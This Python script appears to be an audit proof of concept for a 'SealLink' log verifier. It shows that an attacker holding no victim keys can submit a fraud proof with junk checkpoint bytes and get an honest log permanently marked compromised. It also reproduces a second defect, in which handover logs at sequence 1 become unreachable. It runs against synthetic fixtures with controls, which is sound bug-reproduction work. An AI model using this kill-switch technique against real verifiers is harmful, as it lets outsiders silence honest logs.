#!/usr/bin/env python3
"""PoC B-01 (BLOCKER): Universal Unauthenticated 0x14 Log Kill-Switch via Mode 4 cp_next_raw_hex
+ Unreachable Handover seq==1 Mode 4 cp_next_raw_hex.

Refs:
  - tools/seallink_verifier.py:9366, 9379-9408, 9911-9954, 10015-10031
  - schemas/log.schema.json:510-556

Exit 0 iff reproduced (with positive and negative controls).
"""
from __future__ import annotations

import copy
import sys
from pathlib import Path

REPO_ROOT = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(REPO_ROOT / "tools"))

import build_draft11_suite as bd11
import build_refusal_matrix as rm
import seallink_ref as sl
import seallink_verifier as sv


def main() -> int:
    v = sv.Tier1Verifier(require_jsonschema=True)
    eco = bd11._build_log_ecosystem("poc-b01-victim", role="release", with_4_checkpoints=True)
    victim_log_id = eco["log_id"]

    # Negative control: Honest victim checkpoint verifies cleanly before attack
    j = sv.FencedJournal(rm._h32("poc-b01-journal"), chain_scope=("main", rm.GENESIS_MAIN))
    ch_victim = sv.ChainView(rm.normalize_chain_fixture(copy.deepcopy(eco["chain_at_cp1"])))
    neg_res = v.verify_log_checkpoint(eco["cp1_env"], eco["cp1_tx"], ch_victim, journal=j)
    assert neg_res.verdict == "ADMIT", f"[NEG] Expected honest victim cp1 ADMIT, got {neg_res}"
    print(f"[NEG] Honest victim log {victim_log_id[:16]}... cp1 verified cleanly: {neg_res.verdict}")

    # Positive control 1: Unprivileged attacker with ZERO victim keys and ZERO victim txs
    # broadcasts two Profile-W txs using attacker's own UTXO committing non-JSON bytes ("pwned")
    # and submits Mode 4 LogFraudProof targeting victim_log_id with cp_prev omitted.
    att_k = rm._kp("poc-b01-attacker")
    att_pol = {"kind": "key", "pk": att_k["comp"]}
    att_spk = sl.compile_script_policy(att_pol)[0].hex()
    att_fund_tx = rm._h32("poc-b01-att-fund")
    att_gen_tx = rm._h32("poc-b01-att-gen")
    att_cp_tx = rm._h32("poc-b01-att-cp")
    junk = b"not-even-json"
    junk_sha = sl.sha256(junk).hex()

    ch_dict = copy.deepcopy(eco["chain_at_cp1"])
    ch_dict["txs"][att_fund_tx] = {
        "confirmed_height": 749970,
        "outputs": {"0": {"script_pubkey_hex": att_spk, "spent_by_txid": att_gen_tx}},
    }
    ch_dict["txs"][att_gen_tx] = {
        "confirmed_height": 749980,
        "inputs": [rm.make_policy_input(att_fund_tx, 0, att_pol)],
        "outputs": {"0": {"script_pubkey_hex": att_spk, "spent_by_txid": att_cp_tx}},
    }
    ch_dict["txs"][att_cp_tx] = {
        "confirmed_height": 749985,
        "inputs": [rm.make_policy_input(att_gen_tx, 0, att_pol)],
        "opreturn_hex": sl.encode_opreturn(0x14, junk_sha).hex(),
        "outputs": {"1": {"script_pubkey_hex": att_spk}},
    }
    ch_att = sv.ChainView(rm.normalize_chain_fixture(ch_dict))

    fraud_proof = {
        "type": "seallink-log-fraud/1",
        "network": "main",
        "genesis": rm.GENESIS_MAIN,
        "role": "release",
        "log_id": victim_log_id,
        "genesis_seal_outpoint": {"txid": att_gen_tx, "vout": 0},
        "fraud_mode": "invalid_checkpoint_chain",
        "cp_next_raw_hex": junk.hex(),
        "cp_next_txid": att_cp_tx,
    }
    res_kill = v.verify_log_fraud(fraud_proof, ch_att, journal=j)
    assert res_kill.verdict == "ADMIT", f"[POS-1] Expected ADMIT (kill-switch), got {res_kill}"
    assert res_kill.details.get("fraud_proven") is True
    assert j.lookup_closure({"log_id": victim_log_id, "role": "release", "subject_kind": "log"}) is not None

    # Victim's honest log is now permanently dead (LOG_COMPROMISED) on this verifier!
    res_after = v.verify_log_checkpoint(eco["cp1_env"], eco["cp1_tx"], ch_att, journal=j)
    assert res_after.verdict == "REFUSE" and res_after.refusal_code == "LOG_COMPROMISED", res_after
    print(f"[POS-1] Unprivileged Mode 4 kill-switch ADMITTED & killed victim log -> {res_after.refusal_code}")

    # Positive control 2 (companion Mode 4 defect): Handover log (predecessor_log_id set)
    # at seq == 1 with cp_next_raw_hex is completely unreachable (target_issuer_cp is None -> CHAIN_FRAME_INVALID)
    fraud_handover_seq1 = {
        **fraud_proof,
        "log_id": rm._h32("poc-b01-handover-l2"),
        "predecessor_log_id": victim_log_id,
    }
    res_ho = v.verify_log_fraud(fraud_handover_seq1, ch_att)
    assert res_ho.verdict == "REFUSE" and res_ho.refusal_code == "CHAIN_FRAME_INVALID", res_ho
    print(f"[POS-2] Handover seq==1 Mode 4 cp_next_raw_hex unreachable: {res_ho.verdict} {res_ho.refusal_code}")

    print("PASS: B-01 reproduced cleanly.")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
